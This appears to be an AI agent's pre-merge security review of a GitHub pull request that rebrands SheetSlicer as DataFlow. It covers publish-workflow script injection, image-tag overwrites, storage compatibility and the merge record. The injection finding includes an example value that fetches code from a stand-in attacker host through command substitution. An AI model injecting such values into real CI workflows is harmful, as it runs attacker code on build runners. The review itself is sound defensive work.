# Pre-merge review (A4) — PR #2 `feat/dataflow-rebrand-foundation`

- **PR:** Cyxno/sheetslicer#2 "feat: rebrand SheetSlicer as DataFlow" (OPEN)
- **Head:** `936af68ae88c03bdd2d9f8d2f0c3657ca81119d9` · **Base:** `main@bbcb20b`
- **Scope reviewed:** full net diff `git diff bbcb20b...HEAD` (71 files, +4252/−155),
  the A2/A3 commit pairs that added and removed temporary CI steps, and the final
  state of `.github/workflows/publish-ghcr.yml`, `.github/workflows/ci.yml`,
  `Dockerfile`, `docker-compose.yml`, `package.json`, `nginx/default.conf.template`,
  storage identifiers, and brand components. Read-only review; this file is the
  only artifact produced. No e2e run performed (CI evidence used, per brief);
  unit tests run locally (see Verification).

## Recommendation: GO-WITH-FOLLOWUPS

No critical or major findings. The publish workflow's new SHA-pinned mode does
not widen the trusted population (dispatch already requires write access) and
fails closed on every non-injection mismatch path. Storage identifiers are
byte-identical to base and now test-guarded. The net diff contains no unintended
production-config, dependency, or secret changes, and the temporary A2/A3 CI
steps net to zero.

Follow-ups below should land before the next publish by anyone other than the
repo owner, and the MIME fix before DataFlow is promoted as an installable PWA.
None blocks merging this PR.

---

## Findings by severity

### Critical

_None._

### Major

_None._ The two medium findings are both gated on a write-access dispatcher —
the same principal already trusted to push branches, create/move tags, merge,
and (pre-PR) publish any tagged tree. No new principal gains publish capability.

### Medium

#### M1. Direct `${{ inputs.* }}` interpolation into `run:` scripts (script injection)

- **New in this PR:** `source_sha` is interpolated twice inside the verify
  script — `.github/workflows/publish-ghcr.yml:52`
  (`[ -n "${{ inputs.source_sha }}" ]`) and `:53`
  (`test "$(git rev-parse HEAD)" = "${{ inputs.source_sha }}"`).
- **Pre-existing:** `image_tag` is interpolated the same way at
  `.github/workflows/publish-ghcr.yml:68-69` (base `bbcb20b` lines 55–56,
  unchanged by this PR).
- GitHub substitutes the raw input text into the script before bash parses it.
  Inside double quotes, `$(...)` and backticks still execute, so a value such
  as `$(curl evil.example/x.sh)` runs arbitrary commands on the runner even
  though the surrounding `test` would then fail. This defeats the pin's intent:
  the one value meant to be inert data becomes code.
- **Severity given the trust boundary: medium (defense-in-depth), not blocking.**
  Only write-access users can dispatch (see Q1), and such a user can already
  publish an arbitrary commit's image through this same workflow with the same
  token — the marginal gain from injection today is ≈0. It matters because
  (a) it silently converts a data input into code execution, contrary to the
  pin's purpose; (b) the calculus changes if dispatch rights ever widen
  (environment approvers, a fine-grained PAT with workflows+packages write);
  and (c) it is the exact pattern GitHub's Actions security guidance flags.
- **Recommended follow-up (small):** map inputs through `env:` — the file
  already does this correctly for `image_name` (`publish-ghcr.yml:36-37`),
  making the other inputs internally inconsistent — and validate format:
  `source_sha` against `^[0-9a-f]{40}$`, `image_tag` against the Docker tag
  grammar `^[\w][\w.-]{0,127}$`. Env values are never re-parsed as shell code.

#### M2. Arbitrary `image_name`/`image_tag` can overwrite published release tags

- `image_name` (`publish-ghcr.yml:19-22`, via safe `env:` at `:37`) and
  `image_tag` (`:15-18`) are free-form dispatcher inputs; the workflow performs
  no allowlist check and no "tag already exists" check before
  `docker push` (`:69`). A dispatcher can therefore overwrite, e.g.,
  `ghcr.io/cyxno/sheetslicer-web:0.5.0` (default name) or
  `ghcr.io/cyxno/dataflow:0.5.1` (the A3-published package) with different content.
- **Classification: capability pre-existing** (identical free-form inputs on
  base `bbcb20b:15-22,55-57`). **This PR widens the reachable content** for
  such an overwrite from "a commit bearing a tag" to "any commit" via
  `source_ref`+`source_sha` — significant only if the repo's release process
  relies on protected tags as a gate; tag-protection settings are not visible
  in-tree, so treat that reliance as unknown. GHCR offers no in-workflow
  immutability guard here; any package-level protection would be external.
- **Severity: medium, non-blocking** — exploitation still requires a
  write-access dispatcher (already trusted to publish). Follow-up options:
  prefix-allowlist `image_name`, refuse when the target manifest already
  exists (unless an explicit `force` input), or gate the job behind a
  GitHub `environment:` with required reviewers.

### Low

#### L1. `source_ref` without `source_sha` has surprising semantics; tag name never compared

- With `source_sha` empty, verify falls to `git describe --tags --exact-match HEAD`
  (`publish-ghcr.yml:56`). So `source_ref` alone publishes **only** if the
  branch tip is exactly tagged; an untagged branch tip fails closed (before
  login/build) — safe, but surprising for anyone expecting "build this branch".
- In both that mode and legacy tag mode, the printed tag is never compared to
  `inputs.tag`. If several tags point at HEAD, `git describe` picks one
  arbitrarily; a wrong/unexpected tag on the same commit passes. Pre-existing
  in legacy mode (base `:44` same shape); consequences are labeling errors
  (e.g. image_tag `9.9.9` over a `v0.5.0` tree) by an honest dispatcher,
  not unauthorized content. Follow-up: capture describe output and compare
  to `inputs.tag` when `source_sha` is empty.

#### L2. Checkout credential persistence left at default

- `actions/checkout@v4` (`publish-ghcr.yml:43-46`) defaults to
  `persist-credentials: true`, leaving the job token in `.git/config` on the
  runner. Impact here is well mitigated: `.dockerignore:3` excludes `.git`
  from the build context, the runtime stage copies only `dist`
  (`Dockerfile:25`), and build-stage code therefore cannot read host `.git`
  config. Residual: any runner-host code execution could read it; the token
  is job-scoped and limited to `contents:read` + `packages:write`
  (`publish-ghcr.yml:32-34`). Follow-up (one line): `persist-credentials: false`
  — the workflow never pushes via git.

#### L3. `GITHUB_TOKEN` inlined in the login script

- `publish-ghcr.yml:60` echoes the token into `docker login --password-stdin`.
  This is the correct stdin pattern (not a CLI argument), GitHub masks secret
  values in logs, and `docker login` does not print the password; no secret
  exposure in logs is expected. Hygiene follow-up only: pass via `env:` with
  `printf '%s' "$GITHUB_TOKEN"`. Note `github.actor` interpolation on the same
  line is a GitHub-constrained username, not free-form input — not an injection vector.

#### L4. No input format validation (fail-closed, but brittle)

- `source_sha` accepts any string: short SHAs, uppercase hex, or garbage all
  fail the exact string `test` at `:53` (closed), as does a SHA that is not
  the checked-out ref's tip. `image_tag` garbage fails at `docker build`.
  Safe outcomes, poor diagnostics; subsumed by the M1 fix (env + regex), which
  would also let the workflow print a clear "SHA must be 40 hex chars" error.

#### L5. Hardcoded OCI version will drift

- `Dockerfile:32` pins `org.opencontainers.image.version="0.5.1"` as a literal
  duplicating `package.json` (`"version": "0.5.1"`). They match today; nothing
  fails when they diverge at the next release. Follow-up: derive from a build
  arg in the publish workflow, or note the pairing in release docs. (The
  `source` label still naming the `sheetslicer` repo is intentional and
  commented at `Dockerfile:27-29`.)

#### L6. PWA manifest served as `application/octet-stream` — follow-up, not a merge blocker

- `public/manifest.webmanifest` (new) is served by stock nginx:1.27-alpine
  mime types, which lack `.webmanifest`; `nginx/default.conf.template` sets no
  `types{}` mapping (and is unchanged by this PR), so browsers receive
  `application/octet-stream`, and `X-Content-Type-Options: nosniff`
  (`nginx/default.conf.template:16`) blocks sniffing-based rescue. Practical
  effect: the manifest is not accepted → PWA installability (install prompt,
  standalone display) is broken. The app itself is unaffected — A3's browser
  smoke against the published image rendered home/editor/import/export with
  0 console/page errors (`docs/rebrand/DATAFLOW-REBRAND-COMPLETION.md:244-250`).
- **Judgement: LOW — must fix before promoting the PWA, must not block this merge.**
  `ghcr.io/cyxno/dataflow:0.5.1` was already published from `8941110`
  (completion doc `:226-243`), whose product tree is identical to final head
  (later commits only add/remove a CI step and docs). Fixing the template
  pre-merge would make `main` diverge from the published 0.5.1 image until a
  republish, trading a cosmetic defect for a provenance mismatch. Better
  sequence: merge as-is → add
  `types { application/manifest+json webmanifest; }` (or an exact-match
  `location = /manifest.webmanifest` with `default_type application/manifest+json`)
  → republish SHA-pinned (new `0.5.2`, or overwrite `0.5.1` with a documented
  digest change) → verify with `curl -I` against the running container.
  Already flagged for A4 at completion doc `:251-254` — concur with that text.

### Nit / informational

- `docker-compose.yml` renames service/container/image to `dataflow`
  (`docker-compose.yml:10-13`) — intended rebrand. Existing Compose installs
  will recreate the container once; there are no volumes and app state is
  browser-side, so no data loss. `DATAFLOW_PORT` is preferred with the legacy
  `SHEETSLICER_PORT` still honored (`docker-compose.yml:19`) — good backwards
  compatibility.
- XML export namespace URN changes `urn:sheetslicer:namespace:` →
  `urn:dataflow:namespace:` (`src/lib/formats/xml-writer.ts:409`), alongside
  creator/generator metadata (`src/lib/xlsx-writer.ts:237,241`,
  `src/lib/formats/ods-writer.ts:224`) and default sheet/download names.
  These are intentional output identifiers (commit `406762e`), covered by
  updated tests; downstream consumers keying on the URN string would notice.
  Not a storage identifier — no compatibility requirement.
- `public/favicon.svg` is a simplified 32-grid adaptation of the 48-grid
  `DataFlowMark` artwork — same mark family, consistent appearance; not a defect.

---

## Publish workflow — explicit answers

Final state reviewed: `.github/workflows/publish-ghcr.yml:1-70` at head `936af68`.
Net change vs base: only the two new inputs (`:23-30`), the ref expression
(`:46`), and the verify branch (`:48-57`). Permissions (`:32-34`), `env`
(`:36-37`), login (`:60`), and build/push (`:62-70`) are unchanged from base.

### Q1. Can it publish only intended trusted source code? Who can dispatch?

- **Who:** `workflow_dispatch` triggering requires **write access to the
  repository** (GitHub docs, *Manually running a workflow*). Fork PR authors
  and read-only users cannot dispatch. The dispatch ref selects the workflow
  file version — A3 demonstrably ran this branch's extended workflow pre-merge
  to publish `dataflow:0.5.1` (completion doc `:226-234`).
- **What "only intended" means here:** with `source_sha` set, the built tree
  is provably the commit the dispatcher named (`HEAD` asserted at `:53`;
  run log prints HEAD at `:51`). Without it, the tree is the resolved
  `source_ref`/`tag` tip, gated by tag exact-match. There is no third-party
  influence path: all inputs come from the dispatcher, and the checked-out
  tree's own `Dockerfile`/build scripts are what run (by design — a publish
  workflow inherently executes the tree it publishes, inside the isolated
  Docker build stage).
- **Limit:** the pin is dispatcher-chosen (`source_ref` and `source_sha` are
  both inputs), so it guarantees *reproducibility and auditability* ("built
  exactly commit X"), not authorization beyond the dispatcher. Authorization
  remains exactly what it was pre-PR: write-access users are trusted to
  publish. The PR expands *what* such a user can publish in one dispatch
  (any commit vs any tagged commit) without expanding *who*.

### Q2. Input validation and fail-open paths

No format validation exists on any input (see L4/M1). Truth table
(`ref: ${{ inputs.source_ref || inputs.tag }}` at `:46`; SHA assert `:52-54`;
else tag describe `:56`):

| source_ref | source_sha | Checkout | Verify | Outcome |
|---|---|---|---|---|
| set | set | that ref | `HEAD == source_sha` | Publishes iff ref tip (or the ref itself, if a SHA) is that commit. **Fail-closed** on mismatch/move. |
| set | empty | that ref | `git describe --exact-match` | Passes **only if tip is exactly tagged** (any tag); untagged branch fails before build. Fail-closed, surprising (L1). |
| empty | set | `inputs.tag` | `HEAD == source_sha` | Tag+SHA double-pin: strongest mode. Fail-closed if tag moved. |
| empty | empty | `inputs.tag` (default `v0.5.0`; required) | tag describe | Legacy mode, unchanged. An empty tag sent via API checks out the dispatch ref instead, which then fails describe unless tagged — fail-closed. |

The only fail-open-flavored path is shell injection via crafted
`source_sha`/`image_tag` values (M1) — code executes during the `run:` script
itself, before any assertion. That requires a write-access dispatcher.

### Q3. Script/expression injection — severity and recommendation

Covered as M1. Summary: `source_sha` (new, `:52-53`) and `image_tag`
(pre-existing, `:68-69`) are interpolated into a bash script inside double
quotes; `$(...)`/backticks execute. `image_name` is already env-mapped
(`:37`) and safe; `github.actor` (`:60`) is constrained. **Recommendation:
yes, adopt `env:` mapping for `source_sha` and `image_tag` plus regex
validation** — near-zero cost, removes the class entirely, and makes the file
internally consistent. Rated medium/non-blocking solely because the dispatcher
trust boundary already grants equivalent publish capability.

### Q4. Secrets handling

- Token: built-in `GITHUB_TOKEN` only; no stored secrets, no third-party
  actions (header comment `:1-5` accurate). Job-scoped, auto-expires at job end.
- Permissions: least-privilege `contents: read` + `packages: write`
  (`:32-34`), unchanged by this PR; no `id-token`/attestation scopes
  (consistent with `--provenance=false --sbom=false` at `:68`, a documented
  registry constraint at `:65-67`).
- Login via stdin (`:60`): correct pattern; value masked in logs (L3).
- Checkout persistence: default-true (L2), mitigated by `.dockerignore:3`
  (`.git` excluded from build context) and dist-only runtime copy
  (`Dockerfile:25`).
- No secret material anywhere in the diff (content scan; sole hit is a
  roadmap sentence stating `?api_key=` is unsupported — `docs/roadmap/0.6.0-API-DATA-SOURCES.md`).

### Q5. TOCTOU / race between checkout and SHA assertion

- Ref moved between dispatch and checkout: caught by the `source_sha`
  assertion (`:53`) — this is the pin's main value. In tag-only mode, a tag
  force-moved in that window yields the new target with no name comparison
  (L1, pre-existing).
- Ref moved after checkout: irrelevant — the build uses the local tree;
  remote moves cannot mutate it.
- Between verify (`:48-57`) and build (`:62-70`): sequential steps in one job
  on one runner; only `docker login` intervenes and does not touch the tree.
  No other actor has access to the runner workspace. No exploitable window.
- Step ordering is correct: verify runs before login/build/push, and
  `set -euo pipefail` (`:50`, `:64`) makes any failure abort the job.

### Q6. Overwriting protected tags via `image_name`/`image_tag`

Yes, possible (M2). **Pre-existing capability** — base had the same free-form
inputs and push. **Introduced-by-PR:** only the widened content set (any-SHA
source). Neither mode checks for an existing manifest/digest before pushing.

---

## No unintended changes — verified

- **ci.yml net diff vs base is only the intended lines** (`git diff`):
  image `sheetslicer:ci` → `dataflow:ci`, container `sheetslicer-ci` →
  `dataflow-ci`, smoke grep `"SheetSlicer"` → `"DataFlow"`
  (`.github/workflows/ci.yml:44,47,53`). The A2 screenshot step
  (`974a9a5`/`eef2449`, removed in `86df4e0`) and A3 smoke step
  (`1875ab3`, removed in `936af68`) leave zero net trace — confirmed by
  reading the final file and the net diff.
- **Dependencies unchanged:** `package.json` changes are only
  `name`/`version`/`description` (`sheetslicer`→`dataflow`, `0.5.0-rc.1`→`0.5.1`);
  `dependencies`, `devDependencies`, `scripts`, `packageManager` verified
  byte-equal to base programmatically, and `pnpm-lock.yaml` is untouched
  (`git diff --quiet` exit 0). No dependency additions.
- **No secrets/.env:** no `.env*`/key files in the diff; content scan clean
  (see Q4).
- **Production config:** the only two production-config files touched are
  `Dockerfile` (+9 lines, OCI labels only, `Dockerfile:27-34`; runtime stage
  otherwise identical) and `docker-compose.yml` (intended rename + port-env
  fallback, above). Everything else build/runtime-relevant is untouched:
  `vite.config.ts`, `svelte.config.js`, `tsconfig.json`, `vitest.config.ts`,
  `playwright.config.ts`, `nginx/default.conf.template`, `.dockerignore`,
  `pnpm-workspace.yaml` (each `git diff --quiet` clean). Note the MIME fix is
  therefore correctly *absent* from this PR (L6).
- **Remaining 71-file scope** is all on-brief: rebrand docs/roadmap under
  `docs/`, brand assets + PWA icons/manifest under `public/`, copy/metadata
  strings in `src/` (locales ×4, export writers, sheet/download defaults),
  `DataFlowMark`, README/CHANGELOG/CONTRIBUTING/SECURITY/issue templates,
  re-shot `docs/screenshot.png`, and tests (`storage-compat.test.ts`,
  `tests/rebrand-compat.spec.ts`, updated unit expectations). No storage
  renames (next section); no unrelated refactors spotted in the `src` diffs
  (format adapters are 2-line string changes).

## Compatibility spot-check (final head)

- **IndexedDB:** `DB_NAME = 'sheetslicer'`, `STORE = 'projects'`
  (`src/lib/storage.ts:63-64`) — values unchanged from base (now exported +
  FROZEN comment, `:56-64`). Guarded by `src/lib/storage-compat.test.ts`,
  which seeds the literal legacy name rather than the constants.
- **All 7 localStorage keys byte-identical to base** (diff adds trailing
  FROZEN comments only):
  `sheetslicer-import-profiles-v1` (`src/lib/import-profiles.ts:52`),
  `sheetslicer-filter-presets-v1` (`src/lib/presets.ts:18`),
  `sheetslicer-recipes-v1` (`src/lib/recipes.ts:348`),
  `sheetslicer-cleaning-profiles-v1` (`src/lib/profiles.ts:42`),
  `sheetslicer-export-templates-v1` (`src/lib/export-templates.ts:48`),
  `sheetslicer-locale` (`src/lib/i18n.svelte.ts:21`),
  `sheetslicer-theme` (`src/App.svelte:129`, `index.html:20`).
- **Brand consistency:** `DataFlowMark` (`src/components/DataFlowMark.svelte`,
  `currentColor`, aria-hidden) used in the app header (`src/App.svelte:559`)
  and home hero (`src/components/Home.svelte:70`), replacing `Table2`;
  wordmark renders `Data` + accent `Flow` (`src/App.svelte:562`); hero title
  copy is locale-driven (`src/lib/locales/en.ts:30`). Static assets
  (`docs/rebrand/assets/dataflow-mark.svg`, `public/favicon.svg`, PNG icons)
  are the same mark family.

## Verification performed

- `git diff bbcb20b...HEAD` (full), per-file diffs for workflows, Dockerfile,
  compose, package.json, storage, exports; `gh pr view 2` confirms head
  `936af68`, 71 files, OPEN.
- CI on head (GitHub): `build-and-test` ✓ (includes frozen-lockfile install,
  typecheck, unit, Playwright e2e, production build) and `docker` ✓ —
  via `gh pr checks 2`. No e2e re-run locally, per brief.
- Local unit tests: `pnpm test` → **531 passed (32 files)**, including the new
  `storage-compat.test.ts` guards. (Run output only; working tree still clean.)
- Programmatic base-vs-head comparison of `package.json` dependency/script
  subtrees; secret-pattern scan over added diff lines; `git diff --quiet`
  checks for untouched configs and lockfile.
- Dispatch-permission and workflow-version behavior cross-checked against
  GitHub docs (*Manually running a workflow*).

## Suggested follow-up order (post-merge)

1. M1 (+L4): `env:`-map `source_sha`/`image_tag` in publish workflow; regex-validate.
2. L2/L3: `persist-credentials: false`; token via `env:`.
3. L1: compare `git describe` output to `inputs.tag` in tag mode.
4. L6: nginx MIME mapping for `.webmanifest`; republish SHA-pinned; `curl -I` verify.
5. M2 (optional, process): existing-tag overwrite guard or `environment:` approval gate.
6. L5: single-source the OCI version label.

## Merge registration (A4 Fase 3, 2026-12-13)

- Preflight at merge time: PR OPEN, head exactly `936af68…`, base `main`
  @ `bbcb20b…` (no drift), MERGEABLE, checks green, diff unchanged
  (71 files, +4252/−155).
- **Squash-merged** 2026-12-13T19:39:23Z → merge commit
  **`cade2f7f1726a9c09aaa6be7173113a9ca45ba2d`**
  ("feat: rebrand SheetSlicer as DataFlow (#2)"). Feature branch retained.
- Tree identity proof: `git diff 936af68… cade2f7…` is empty — squash applied
  exactly the reviewed content.
- Post-merge CI on `main` @ `cade2f7…`: run **`49154584788`** — `build-and-test`
  ✓ (unit 32 files passed; **e2e 79 passed**), `docker` ✓.
- GHCR read-only re-check: `dataflow:0.5.1` digest unchanged
  (`5717b43f…`), public; `sheetslicer:0.5.0` unchanged (`8bc51f2a…`);
  no new publish runs after the merge.
- This file is recorded locally only and intentionally **not** committed
  (a direct push to `main` is outside the A4 Fase 3 scope).
- Follow-ups M1/M2/MIME/persist-credentials remain open, registered for A5.
